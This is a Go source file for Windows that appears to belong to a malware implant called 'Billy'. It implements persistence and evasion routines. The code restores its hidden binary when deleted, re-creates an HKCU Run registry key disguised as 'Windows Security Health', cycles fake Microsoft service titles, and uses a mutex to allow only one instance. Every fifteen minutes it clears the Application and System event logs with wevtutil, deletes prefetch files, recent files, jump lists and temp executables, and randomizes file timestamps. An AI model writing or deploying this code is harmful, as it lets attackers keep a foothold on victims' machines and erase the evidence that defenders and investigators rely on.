//go:build windows

package guardprocesses

import (
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/domain/constants"
	"crypto/rand"
	"encoding/binary"
	"log/slog"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"time"
	"unsafe"

	"golang.org/x/sys/windows"
	"golang.org/x/sys/windows/registry"
)

type windowsGuardProcesses struct{}

func newGuardProcesses() GuardProcesses {
	return &windowsGuardProcesses{}
}

func (g *windowsGuardProcesses) BackgroundTasks() {
	slog.Info("[*] Stage 4: Launching background tasks (Windows)")

	go g.goroutine1_Watchdog()
	go g.goroutine2_MutexCheck()
	go g.goroutine3_RegistryWatchdog()
	go g.goroutine4_ProcessCamouflage()
	go g.goroutine5_AntiForensics()

	slog.Info("[+] All background tasks running")
}

func (g *windowsGuardProcesses) goroutine1_Watchdog() {
	for {
		time.Sleep(30 * time.Second)

		if _, err := os.Stat(constants.HiddenPath_Windows); os.IsNotExist(err) {
			slog.Info("[!] Watchdog: Binary missing, restoring...")
			restoreBinaryWindows()
		}

	}
}

func restoreBinaryWindows() {
	selfExe, err := os.Executable()
	if err != nil {
		return
	}

	selfData, err := os.ReadFile(selfExe)
	if err != nil {
		return
	}

	os.MkdirAll(constants.PersistenceDir_Windows, 0700)
	os.WriteFile(constants.HiddenPath_Windows, selfData, 0755)

	_ = masquerading.Camouflage(constants.HiddenPath_Windows)
}

func (g *windowsGuardProcesses) goroutine2_MutexCheck() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procCreateMutexW := kernel32.NewProc("CreateMutexW")

	mutexName, err := windows.UTF16PtrFromString("Global\\WindowsSecurityHealth")
	if err != nil {
		return
	}

	handle, _, lastErr := procCreateMutexW.Call(0, 0, uintptr(unsafe.Pointer(mutexName)))
	if handle == 0 || lastErr == windows.ERROR_ALREADY_EXISTS {
		slog.Info("[!] Another instance detected, exiting")
		os.Exit(0)
	}

	for {
		time.Sleep(5 * time.Minute)
	}
}

func (g *windowsGuardProcesses) goroutine3_RegistryWatchdog() {
	for {
		time.Sleep(1 * time.Minute)

		keyPath := `Software\Microsoft\Windows\CurrentVersion\Run`
		valueName := "Windows Security Health"

		key, err := registry.OpenKey(
			registry.CURRENT_USER,
			keyPath,
			registry.QUERY_VALUE,
		)
		if err != nil {
			continue
		}

		value, _, err := key.GetStringValue(valueName)
		key.Close()

		if err != nil || !strings.Contains(value, constants.PersistenceName_Windows) {
			slog.Info("[!] Registry key missing, restoring...")
			key, _ := registry.OpenKey(
				registry.CURRENT_USER,
				keyPath,
				registry.SET_VALUE,
			)
			key.SetStringValue(valueName, constants.HiddenPath_Windows)
			key.Close()
		}
	}
}

func (g *windowsGuardProcesses) goroutine4_ProcessCamouflage() {
	for {
		time.Sleep(5 * time.Minute)
		disguiseProcessWindows()
	}
}

func disguiseProcessWindows() {
	kernel32 := windows.NewLazyDLL("kernel32.dll")
	procSetConsoleTitle := kernel32.NewProc("SetConsoleTitleW")

	fakeTitles := []string{
		"Windows Security Health Service",
		"Microsoft Windows Operating System",
		"Windows Update Service",
	}

	titleIndex := time.Now().Unix() % int64(len(fakeTitles))
	title, _ := windows.UTF16PtrFromString(fakeTitles[titleIndex])
	procSetConsoleTitle.Call(uintptr(unsafe.Pointer(title)))
}

func (g *windowsGuardProcesses) goroutine5_AntiForensics() {
	for {
		time.Sleep(15 * time.Minute)
		cleanEventLogs()
		cleanPrefetch()
		cleanRecentFiles()
		cleanTempFiles()
		randomizeTimestampsWindows()
	}
}

func cleanEventLogs() {
	logs := []string{"Application", "System"}

	for _, log := range logs {
		cmd := exec.Command("wevtutil", "cl", log)
		cmd.SysProcAttr = &windows.SysProcAttr{HideWindow: true}
		cmd.Run()
	}
}

func cleanPrefetch() {
	prefetchDir := filepath.Join(os.Getenv("WINDIR"), "Prefetch")
	exeName := strings.TrimSuffix(constants.PersistenceName_Windows, ".exe")

	matches, _ := filepath.Glob(filepath.Join(prefetchDir, exeName+"*.pf"))
	for _, match := range matches {
		os.Remove(match)
	}
}

func cleanRecentFiles() {
	recentDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent")
	os.RemoveAll(recentDir)
	os.MkdirAll(recentDir, 0700)

	jumpListsDir := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Recent", "AutomaticDestinations")
	os.RemoveAll(jumpListsDir)
}

func cleanTempFiles() {
	tmpDirs := []string{
		os.TempDir(),
		filepath.Join(os.Getenv("LOCALAPPDATA"), "Temp"),
		filepath.Join(os.Getenv("WINDIR"), "Temp"),
	}

	for _, dir := range tmpDirs {
		matches, _ := filepath.Glob(filepath.Join(dir, "*.exe"))
		for _, match := range matches {
			if strings.Contains(match, constants.PersistenceName_Windows) {
				os.Remove(match)
			}
		}
	}
}

func randomizeTimestampsWindows() {
	var seed [8]byte
	if _, err := rand.Read(seed[:]); err != nil {
		return
	}
	offset := int64(binary.LittleEndian.Uint64(seed[:]) % uint64(720*time.Hour))
	ftime := windows.NsecToFiletime(time.Now().Add(-time.Duration(offset)).UnixNano())

	paths := []string{
		constants.HiddenPath_Windows,
		filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "WindowsSecurity.lnk"),
	}

	for _, path := range paths {
		ptr, err := windows.UTF16PtrFromString(path)
		if err != nil {
			continue
		}
		handle, err := windows.CreateFile(ptr, windows.GENERIC_WRITE, windows.FILE_SHARE_READ, nil, windows.OPEN_EXISTING, windows.FILE_ATTRIBUTE_NORMAL, 0)
		if err != nil {
			continue
		}
		windows.SetFileTime(handle, &ftime, &ftime, &ftime)
		windows.CloseHandle(handle)
	}
}
